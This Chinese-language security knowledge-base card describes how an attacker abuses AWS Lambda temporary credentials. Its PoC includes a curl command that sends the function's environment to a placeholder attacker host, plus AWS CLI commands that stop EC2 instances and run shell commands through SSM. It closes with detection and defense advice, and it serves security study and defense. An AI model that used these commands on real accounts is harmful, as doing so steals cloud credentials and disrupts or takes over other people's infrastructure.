---
id: cloud-cloud-iam-lambda-runtime-temp-credential-ec2-ssm
title: AWS Lambda 运行时临时凭证利用：env 外带 AK/SK/SESSION_TOKEN，按执行角色权限停控 EC2 与 SSM 执行命令
type: scenario
domain: cloud
path: cloud/cloud-iam
technique: lambda-runtime-temp-credential-ec2-ssm
aliases:
- Lambda 环境变量 AK SK
- AWS_SESSION_TOKEN
- Lambda 临时凭证接管 EC2
- aws_session_token AuthFailure
- aws ec2 stop-instances
- aws ssm send-command
- Lambda IAM 权限横向
tags:
- cloud
- aws
- lambda
- serverless
- iam
- credential
- ec2
- ssm
- lateral-movement
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V817
  verified_at: '2026-11-15T14:22:46+08:00'
  notes: 已对照原文与截图核对：env 外带含 AWS_ACCESS_KEY_ID/SECRET/SESSION_TOKEN(img17/30/56)、缺 aws_session_token 报 AuthFailure(img18)、补 token 后可用、默认角色仅 logs 三项(img22/23 JSON img23)、AmazonEC2FullAccess 532 动作(img38)、区域错误返回空 Reservations 需切 us-east-1(img33-36)、stop-instances 成功(img40/41)、需补 AmazonSSMFullAccess/AmazonEC2RoleforSSM 并重建 token、ssm-agent 缺失(img44)、EC2 挂载实例角色(img47)、send-command 与 list-command-invocations 取回 ifconfig 输出(img48)均与原文一致；『删除 EC2』为 FullAccess 能力推断，原文仅演示 stop。AWS 托管服务无版本字段。dedup 与既有 Lambda env 长期 AK 卡为 related 但链不同（临时凭证+session token+EC2/SSM），append_scenario 成立，--force 使用合理；dup-scan 无涉及 pair。未复跑
---

## 一句话结论

Lambda 运行时环境变量默认包含执行角色的临时凭证 `AWS_ACCESS_KEY_ID`、`AWS_SECRET_ACCESS_KEY`、`AWS_SESSION_TOKEN`；在函数内获得命令执行后可用 `curl`/DNS 把 `env` 外带。用该凭证接管云资源的范围完全取决于执行角色：默认新角色只有 CloudWatch Logs 写权限，而绑定 AmazonEC2FullAccess 的自定义角色可列出并停止/删除 EC2，叠加 AmazonSSMFullAccess 与实例侧 SSM 角色后还可 `ssm send-command` 在 EC2 内执行命令——使用临时凭证时必须同时设置 session token，且注意 CLI 区域设置。

## 原理

- Lambda 的执行角色通过实例元数据/环境注入临时安全凭证：AK 以 `ASIA` 开头，配套 `AWS_SESSION_TOKEN`，有效期有限（角色会话通常 1 小时）。此外 env 还泄露函数名、日志组/流、区域、运行时、`LAMBDA_TASK_ROOT`、`_HANDLER` 等信息。
- 外带方式：命令执行后用 `curl -X POST -d "`env`" ATTACKER:80` 或 DNS 查询把环境变量整体带出；测试环境反向 Shell 会被自动断开，HTTP/DNS 外带更可靠。
- 凭证使用：把 AK/SK 写入 `~/.aws/credentials` 时还必须加 `aws_session_token = <token>`，否则 `aws ec2 describe-instances` 报 `AuthFailure: AWS was not able to validate the provided access credentials`（不是凭证错误，而是缺少会话令牌）。`aws configure` 只提示 AK/SK/区域，token 需手工写配置文件或用环境变量。
- 权限判定：拿到凭证后先 `aws sts get-caller-identity` 确认 ARN（应为 `assumed-role/<role>/<function>`）；能力取决于角色策略。默认「具有基本 Lambda 权限的新角色」只有 `logs:CreateLogGroup`、`logs:CreateLogStream`、`logs:PutLogEvents`；若角色绑定了 `AmazonEC2FullAccess`（532 个动作），则可 `describe-instances`、`stop-instances`、`terminate-instances` 等。
- 区域陷阱：`describe-instances` 在错误区域返回 `{"Reservations": []}`（成功但为空），不是权限失败；用 `aws configure` 把区域改为实例所在区域（如 us-east-1）后才能看到资源。
- SSM 执行命令：`aws ssm send-command --document-name AWS-RunShellScript --parameters commands=ifconfig` 需要角色具备 `ssm:SendCommand`（如 `AmazonSSMFullAccess` + `AmazonEC2RoleforSSM`）；目标 EC2 还需安装并运行 SSM Agent 且挂载实例角色（EC2 Role for AWS Systems Manager）。修改角色后旧会话凭证不会立刻更新，需要重新触发函数获取新 token；实例未运行时也会报 `InvalidInstanceId`/not in valid state。成功后用 `aws ssm list-command-invocations --command-id <id> --details` 取回 ifconfig 等输出。
- 危害边界：能停/改/删 EC2 已可造成业务中断与资源接管；若角色更宽（创建实例、修改安全组、读取 Secrets/SSM 参数、iam 权限），可进一步横向到账号级控制。

## 触发条件

- 已在 Lambda 函数内获得命令执行（事件注入、代码注入、依赖投毒等）。
- 函数执行角色被过度授权（EC2FullAccess、SSMFullAccess 等），或攻击者能以泄露凭证调用对应 API。
- Lambda 可出网到攻击者（HTTP/DNS）以下载/外带凭证与结果；攻击者本地具备 aws cli。
- SSM 场景额外要求目标实例有 SSM Agent 与实例角色，且实例处于运行状态。

## 利用步骤

1. 在 Lambda 内执行 `env` 并通过 HTTP/DNS 外带（如对象 key 注入 `` curl -X POST -d `env` ATTACKER:80.jpeg ``），收集 `AWS_ACCESS_KEY_ID`、`AWS_SECRET_ACCESS_KEY`、`AWS_SESSION_TOKEN` 与区域、函数名。
2. 写入 `~/.aws/credentials`：
   `aws_access_key_id`、`aws_secret_access_key`、`aws_session_token`（三者缺一不可），`aws configure` 设置正确 region。
3. `aws sts get-caller-identity` 确认身份与角色；`aws ec2 describe-instances` 枚举 EC2（为空时先检查区域）。
4. 按权限操作：`aws ec2 stop-instances --instance-ids <id>` 或 terminate；需要命令执行时给角色补 `AmazonSSMFullAccess`/`AmazonEC2RoleforSSM`，重新触发函数刷新 token。
5. 目标实例挂载 SSM 实例角色并确认 `systemctl status amazon-ssm-agent` 运行后：
   `aws ssm send-command --instance-ids <id> --document-name AWS-RunShellScript --parameters commands=ifconfig --output text`；
   `aws ssm list-command-invocations --command-id <id> --details` 取输出。
6. 收集账号内其他资源与凭证，评估是否可进一步持久化/横向。

## PoC

```bash
# 1) 外带 Lambda env（在函数内通过命令注入执行，攻击者 nc -lvnp 80 接收）
curl -X POST -d "`env`" ATTACKER:80
```

```ini
# 2) ~/.aws/credentials：临时凭证必须带 session token
[default]
aws_access_key_id = ASIA...
aws_secret_access_key = ...
aws_session_token = IQoJb3JpZ2luX2VjEPD...
```

```bash
# 3) 身份与 EC2 枚举（注意 region）
aws sts get-caller-identity
aws configure            # 区域改为 us-east-1 等实例所在区域
aws ec2 describe-instances
aws ec2 describe-instances --filters "Name=instance-type,Values=t2.micro" \
  --query "Reservations[].Instances[].InstanceId"
aws ec2 stop-instances --instance-ids i-03f69896b608efa53

# 4) SSM 远程命令（角色已加 SSM 权限、实例有 agent 与实例角色）
aws ssm send-command --instance-ids i-05d0f910ec24e2c22 \
  --document-name "AWS-RunShellScript" --parameters commands=ifconfig --output text
aws ssm list-command-invocations --command-id 9acde1bb-f93f-40b0-a038-94dc74b4c390 --details
```

测试在 AWS 免费账号完成，截图验证了 env 外带、AuthFailure、区域切换、stop-instances 与 SSM 输出；未在本机复跑。

## 变体与关联

- 与 [[cloud-cloud-iam-lambda-env-ak-enumerate-secrets-manager]] 对比：该卡是环境变量中长期 AK（`ENV_ACCESS_KEY`）经 enumerate-iam 枚举后读 Secrets Manager；本卡是运行时临时凭证（含 `AWS_SESSION_TOKEN`）的外带与 EC2/SSM 利用，凭证类型、使用方式（session token）与目标（EC2 控制）不同。
- 其他 Lambda 入口：[[cloud-serverless-lambda-s3-event-key-command-injection]]（事件注入拿到命令执行）、[[cloud-serverless-lambda-vpc-internal-scan]]（VPC 内横向）。
- 同类云凭证利用：[[cloud-cloud-iam-workload-role-policy-selfcheck]]（策略自查）、[[cloud-cloud-iam-aws-backdoor-role-assume-role-persistence]]（持久化）。
- 边界：角色最小权限（仅日志）、凭证过期、区域未切换、实例无 SSM agent/角色时利用受限；AWS Organizations SCP 可能进一步限制动作。

## 检测与防御

- 执行角色最小权限：Lambda 角色不授予 EC2/SSM 管理级权限，按函数需要精细到资源与动作；禁止在环境变量存放长期 AK。
- 网络：限制 Lambda 出网（无 NAT 或出站白名单），阻断异常 HTTP/DNS 外带；SSM 操作集中审计。
- 检测：CloudTrail 监控 `StopInstances`、`TerminateInstances`、`SendCommand` 等来自 Lambda 角色或异常源 IP 的调用；Lambda 日志出现 `env`/curl 外带特征；临时凭证在函数外被使用（源 IP/UA 异常）。
- 响应：轮换/禁用泄露凭证、收紧角色策略、排查 EC2 与 SSM 命令历史、检查是否有后门角色或实例配置变更。
